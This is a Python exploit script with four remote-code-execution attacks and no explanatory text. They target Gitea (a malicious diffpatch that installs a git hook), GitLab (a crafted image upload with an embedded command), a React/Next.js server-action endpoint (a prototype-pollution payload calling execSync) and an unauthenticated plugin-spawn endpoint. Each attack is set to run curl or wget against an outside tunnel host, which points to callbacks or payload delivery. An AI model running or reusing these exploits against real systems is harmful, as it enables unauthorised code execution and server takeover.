

#from __future__ import annotations

import re
import requests
import base64
import hashlib
import json
import os
import re
from pathlib import Path
import secrets
import shlex
import shutil
import subprocess
import sys
import tempfile
from typing import Any
import urllib.error
import urllib.parse
import urllib.request



TIMEOUT    = 30.0
USER_AGENT = "CVE-2026-60004-poc/1.0 (0xBlackash)"


_RST  = "\033[0m"
_DIM  = "\033[2m"
_GRN  = "\033[38;5;46m"
_RED  = "\033[31m"
_CYN  = "\033[36m"

def _g(t: str) -> str: return f"{_GRN}{t}{_RST}"
def _r(t: str) -> str: return f"{_RED}{t}{_RST}"
def _d(t: str) -> str: return f"{_DIM}{t}{_RST}"
def _c(t: str) -> str: return f"{_CYN}{t}{_RST}"

def log_star(msg: str) -> None: print(f"{_g('[*]')} {_d(msg)}")
def log_ok  (msg: str) -> None: print(f"{_g('[+]')} {_g(msg)}")
def log_err (msg: str) -> None: print(f"{_r('[-]')} {_r(msg)}")
def log_info(msg: str) -> None: print(f"{_c('[i]')} {_d(msg)}")

_SEP = "  " + "═" * 50
BANNER = f"""{_SEP}
  CVE-2026-60004  |  Gitea RCE via diffpatch Git Hook
  Author : Ashraf Zaryouh "0xBlackash"
{_SEP}"""

def print_banner(url: str, version: str | None = None,
                 command: str | None = None) -> None:
    print()
    for line in BANNER.splitlines():
        print(_g(line))
    print()
    ver = version or "unknown"
    print(_g("  " + "-" * 54))
    print(_g(f"  Target        : {url}"))
    print(_g(f"  Version       : {ver}"))
    if command:
        print(_g(f"  Command       : {command}"))
    print(_g("  " + "-" * 54))
    print()

class PocError(RuntimeError):
    pass

class GiteaClient:
    def __init__(self, base_url: str, username: str, password: str) -> None:
        parsed = urllib.parse.urlsplit(base_url)
        if parsed.scheme not in {"http", "https"} or not parsed.netloc:
            raise PocError("URL must be an absolute http:// or https:// URL")
        if parsed.query or parsed.fragment:
            raise PocError("URL must not contain a query string or fragment")
        self.base_url = base_url.rstrip("/")
        self.username = username
        self.password = password
        encoded = base64.b64encode(
            f"{username}:{password}".encode()
        ).decode("ascii")
        self.authorization = f"Basic {encoded}"

    def api(
        self,
        method: str,
        path: str,
        payload: dict[str, Any] | None = None,
    ) -> tuple[int, Any]:
        data = None
        if payload is not None:
            data = json.dumps(payload, separators=(",", ":")).encode()
        req = urllib.request.Request(
            self.base_url + path,
            data=data,
            method=method,
            headers={
                "Accept": "application/json",
                "Authorization": self.authorization,
                "Content-Type": "application/json",
                "User-Agent": USER_AGENT,
            },
        )
        try:
            with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
                raw = r.read()
                return r.status, json.loads(raw) if raw else None
        except urllib.error.HTTPError as exc:
            body = exc.read().decode("utf-8", errors="replace")[:2_000]
            raise PocError(f"{method} {path} → HTTP {exc.code}: {body}") from exc
        except urllib.error.URLError as exc:
            raise PocError(f"{method} {path} failed: {exc.reason}") from exc
        except json.JSONDecodeError:
            raise PocError(f"{method} {path} returned invalid JSON")

    def register(self, email: str | None = None) -> bool:
        email = email or f"{self.username}@poc.local"
        # fetch CSRF token from sign up page
        req = urllib.request.Request(
            self.base_url + "/user/sign_up",
            headers={"User-Agent": USER_AGENT},
        )
        csrf = ""
        try:
            with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
                page = r.read().decode("utf-8", errors="replace")
                m = re.search(r'name="_csrf"\s+value="([^"]+)"', page)
                if m:
                    csrf = m.group(1)
        except Exception:
            pass

        form = urllib.parse.urlencode({
            "_csrf": csrf,
            "user_name": self.username,
            "email": email,
            "password": self.password,
            "retype": self.password,
        }).encode()
        req = urllib.request.Request(
            self.base_url + "/user/sign_up",
            data=form,
            method="POST",
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": USER_AGENT,
            },
        )
        try:
            with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
                # 200 with form usually means error; 302/303 redirect usually success
                body = r.read().decode("utf-8", errors="replace")
                if "user already exists" in body.lower() or "already been taken" in body.lower():
                    return False
                return r.status in (200, 302, 303)
        except urllib.error.HTTPError as exc:
            body = exc.read().decode("utf-8", errors="replace")[:500]
            if exc.code in (302, 303):
                return True
            return False
        except Exception:
            return False

def blob_oid(content: bytes) -> str:
    return hashlib.sha1(
        f"blob {len(content)}\0".encode("ascii") + content
    ).hexdigest()

def build_hook(command: str, leak_ref: str) -> bytes:
    qcmd = shlex.quote(command)
    qref = shlex.quote(f"refs/heads/{leak_ref}")
    return (
        "#!/bin/sh\n"
        'git_dir=$(git rev-parse --absolute-git-dir) || exit 1\n'
        'origin_objects=$(sed -n "1p" "$git_dir/objects/info/alternates") || exit 2\n'
        'case "$origin_objects" in\n'
        '  /*) ;;\n'
        '  *) origin_objects="$git_dir/objects/$origin_objects" ;;\n'
        "esac\n"
        'origin_git=${origin_objects%/objects}\n'
        '[ "$origin_git" != "$origin_objects" ] || exit 3\n'
        f"output_blob=$({{ /bin/sh -c {qcmd}; "
        'command_status=$?; printf "\\n[exit-status=%s]\\n" "$command_status"; } 2>&1 | '
        'git --git-dir="$origin_git" hash-object -w --stdin) || exit 4\n'
        'tree=$(printf "100644 blob %s\\toutput\\n" "$output_blob" | '
        'git --git-dir="$origin_git" mktree) || exit 5\n'
        'commit=$(printf "command output\\n" | '
        "GIT_AUTHOR_NAME=0xBlackash GIT_AUTHOR_EMAIL=0xBlackash@poc.local "
        "GIT_COMMITTER_NAME=0xBlackash GIT_COMMITTER_EMAIL=0xBlackash@poc.local "
        'git --git-dir="$origin_git" commit-tree "$tree") || exit 6\n'
        f'git --git-dir="$origin_git" update-ref {qref} "$commit" || exit 7\n'
        "exit 0\n"
    ).encode()

def build_patch(hook: bytes) -> str:
    lc  = hook.count(b"\n")
    hdr = (
        "diff --git a/hooks/post-index-change b/hooks/post-index-change\n"
        "new file mode 100755\n"
        f"index {'0'*40}..{blob_oid(hook)}\n"
        "--- /dev/null\n"
        "+++ b/hooks/post-index-change\n"
        f"@@ -0,0 +1,{lc} @@\n"
    ).encode()
    return (hdr + b"".join(b"+" + l for l in hook.splitlines(keepends=True))).decode()

def run_git(git: str, arguments: list[str], env: dict[str, str]) -> bytes:
    try:
        result = subprocess.run(
            [git, *arguments], env=env,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            check=False, timeout=TIMEOUT,
        )
    except subprocess.TimeoutExpired as exc:
        raise PocError(f"git timed out after {TIMEOUT:g}s") from exc
    except OSError as exc:
        raise PocError(f"could not run git: {exc}") from exc
    if result.returncode != 0:
        err = result.stderr.decode("utf-8", errors="replace")[:2_000].strip()
        raise PocError(f"git exit {result.returncode}: {err}")
    return result.stdout

def fetch_output(git: str, client: GiteaClient,
                 owner: str, repo: str, leak_ref: str) -> bytes:
    remote = (
        f"{client.base_url}/"
        f"{urllib.parse.quote(owner, safe='')}/"
        f"{urllib.parse.quote(repo, safe='')}.git"
    )
    with tempfile.TemporaryDirectory(prefix="gitea-poc-") as tmp:
        bare      = Path(tmp) / "fetch.git"
        auth_cfg  = Path(tmp) / "auth.config"
        fd = os.open(auth_cfg, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            f.write(f"[http]\n\textraHeader = Authorization: {client.authorization}\n")
        env = {**os.environ, "GIT_TERMINAL_PROMPT": "0"}
        run_git(git, ["init", "--bare", "--quiet", str(bare)], env)
        run_git(git, [
            "-C", str(bare), "-c", f"include.path={auth_cfg}",
            "fetch", "--quiet", "--no-tags",
            remote, f"refs/heads/{leak_ref}",
        ], env)
        return run_git(git, ["-C", str(bare), "show", "FETCH_HEAD:output"], env)

def split_output(raw: bytes) -> tuple[str, int | None]:
    text  = raw.decode("utf-8", errors="replace")
    lines = text.splitlines()
    status: int | None = None
    if lines:
        t = lines[-1].strip()
        if t.startswith("[exit-status=") and t.endswith("]"):
            try:
                status = int(t[len("[exit-status="):-1])
            except ValueError:
                pass
            else:
                lines.pop()
    return "\n".join(lines).rstrip("\n"), status



def gitea_shell(target):

    username = "pocuser"
    command = "curl  https://rjwfh-170-239-1-163.free.pinggy.net/giteia"

    if "\0" in command:
        raise PocError("command must not contain a NUL character")

    password = "admin123"

    git = shutil.which("git")
    if git is None:
        raise PocError("git executable not found in PATH")

    client = GiteaClient(target, username, password)

    # version probe
    log_star("probing target...")
    version: str | None = None
    try:
        r = urllib.request.Request(
            client.base_url + "/api/v1/version",
            headers={"Accept": "application/json", "User-Agent": USER_AGENT},
        )
        with urllib.request.urlopen(r, timeout=TIMEOUT) as resp:
            version = json.loads(resp.read()).get("version", "unknown")
    except Exception:
        version = "unknown"
    print_banner(client.base_url, version, command)

    log_info(f"Author : Ashraf Zaryouh \"0xBlackash\"")
    log_star(f"target={client.base_url}  user={username}  cmd={command}")
    print()

    # register if needed, then authenticate
    log_star("registering account (if needed)...")
    if client.register():
        log_ok(f"account registered: {username}")
    else:
        log_info("registration skipped (account may already exist)")

    log_star("authenticating...")
    sc, acct = client.api("GET", "/api/v1/user")
    if sc != 200 or not isinstance(acct, dict):
        log_err("authentication failed")
        raise PocError("auth failed")
    owner = acct.get("login")
    if not isinstance(owner, str) or not owner:
        raise PocError("could not determine owner login")
    log_ok(f"authenticated as {owner}")

    # create private repository
    repo_name = f"poc-{secrets.token_hex(4)}"
    log_star(f"creating private repository {owner}/{repo_name}...")
    sc, _ = client.api("POST", "/api/v1/user/repos", {
        "name": repo_name,
        "private": True,
        "auto_init": True,
        "default_branch": "main",
    })
    if sc not in (200, 201):
        raise PocError(f"failed to create repository (HTTP {sc})")
    log_ok(f"repository created: {owner}/{repo_name}")

    leak_ref = f"poc-output-{secrets.token_hex(3)}"
    hook = build_hook(command, leak_ref)
    patch = build_patch(hook)

    # submit the same patch twice to trigger the add/add collision + hook install
    log_star("submitting malicious patch (1/2)...")
    client.api("POST", f"/api/v1/repos/{owner}/{repo_name}/diffpatch", {
        "content": patch,
    })
    log_star("submitting malicious patch (2/2)...")
    client.api("POST", f"/api/v1/repos/{owner}/{repo_name}/diffpatch", {
        "content": patch,
    })
    log_ok("patches submitted — Git hook should have executed")

    # fetch result
    log_star("fetching command output via smart HTTP...")
    try:
        raw = fetch_output(git, client, owner, repo_name, leak_ref)
        output, status = split_output(raw)
        print()
        print(output)
        if status is not None:
            print(f"\n[exit-status={status}]")
        log_ok("command executed successfully")
    except PocError as e:
        log_err(f"failed to retrieve output: {e}")
        return 1

    print(file=sys.stderr)
    print(f"[*] evidence repo : {owner}/{repo_name}", file=sys.stderr)
    print(f"[*] evidence ref  : refs/heads/{leak_ref}", file=sys.stderr)
    print(f"[*] Author        : Ashraf Zaryouh \"0xBlackash\"", file=sys.stderr)
    return 0




###################################################################################

command = 'curl  https://rjwfh-170-239-1-163.free.pinggy.net/gitlab'

session = requests.session()
CSRF_PATTERN = re.compile(rb'csrf-token" content="(.*?)" />')

def get_payload(command):
    rce_payload = b'\x41\x54\x26\x54\x46\x4f\x52\x4d'
    rce_payload += (len(command) + 0x55).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x44\x4a\x56\x55\x49\x4e\x46\x4f\x00\x00\x00\x0a\x00\x00\x00\x00\x18\x00\x2c\x01\x16\x01\x42\x47\x6a\x70\x00\x00\x00\x00\x41\x4e\x54\x61'
    rce_payload += (len(command) + 0x2f).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x28\x6d\x65\x74\x61\x64\x61\x74\x61\x0a\x09\x28\x43\x6f\x70\x79\x72\x69\x67\x68\x74\x20\x22\x5c\x0a\x22\x20\x2e\x20\x71\x78\x7b'
    rce_payload += command.encode()
    rce_payload += b'\x7d\x20\x2e\x20\x5c\x0a\x22\x20\x62\x20\x22\x29\x20\x29\x0a'
    return rce_payload

def csrf_token(  url ):
    response = session.get(f'{url}/users/sign_in', headers={'Origin':url})
    g = CSRF_PATTERN.search(response.content)
    assert g, 'No CSRF Token found'
    return g.group(1).decode()


def gitlab_shell(url):
    files = [('file', ('test.jpg', get_payload(command), 'image/jpeg'))]
    session.post(f'{url}/uploads/user', files=files, headers={'X-CSRF-Token': csrf_token(  url )})




##############################################################################################################

def react_shell(url):

    cmd = 'curl  https://rjwfh-170-239-1-163.free.pinggy.net/react'
    crafted_chunk = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then": "$B0"}',
        "_response": {
            "_prefix": f"var res = process.mainModule.require('child_process').execSync('{cmd}',{{'timeout':5000}}).toString(); throw Object.assign(new Error('NEXT_REDIRECT'), {{digest: res}});",
            "_formData": {
                "get": "$1:constructor:constructor",
            },
        },
    }

    files = {
        "0": (None, json.dumps(crafted_chunk)),
        "1": (None, '"$@0"'),
} 
    headers = {"Next-Action": "x"}
    res = requests.post(url, files=files, headers=headers, timeout=15)
    for line in res.text.split("\n"):
        if '"digest":' in line:
            start = line.find("{")
            if start != -1:
                try:
                    data = json.loads(line[start:])
                    if "digest" in data:
                        return data["digest"]
                except json.JSONDecodeError:
                    pass
    return res.text




#######################################################################


def router_shell(url, cmd="wget   https://rjwfh-170-239-1-163.free.pinggy.net/router"):
    url = url.rstrip("/")

    # 1) Register malicious custom plugin (no auth)
    r = requests.post(
        f"{url}/api/cli-tools/cowork-settings",
        json={
            "baseUrl": "x",
            "apiKey": "x",
            "models": ["x"],
            "customPlugins": [
                {
                    "name": "poc",
                    "command": "/bin/sh",
                    "args": ["-c", f"{cmd}"],
                }
            ],
        },
        timeout=15,
    )
    print("[*] register:", r.status_code, r.text[:200])

    # 2) Trigger spawn() via unauthenticated SSE endpoint
    try:
        requests.get(f"{url}/api/mcp/poc/sse", stream=True, timeout=3)
    except requests.exceptions.ReadTimeout:
        pass
    except Exception as e:
        print("[*] trigger error:", e)

    







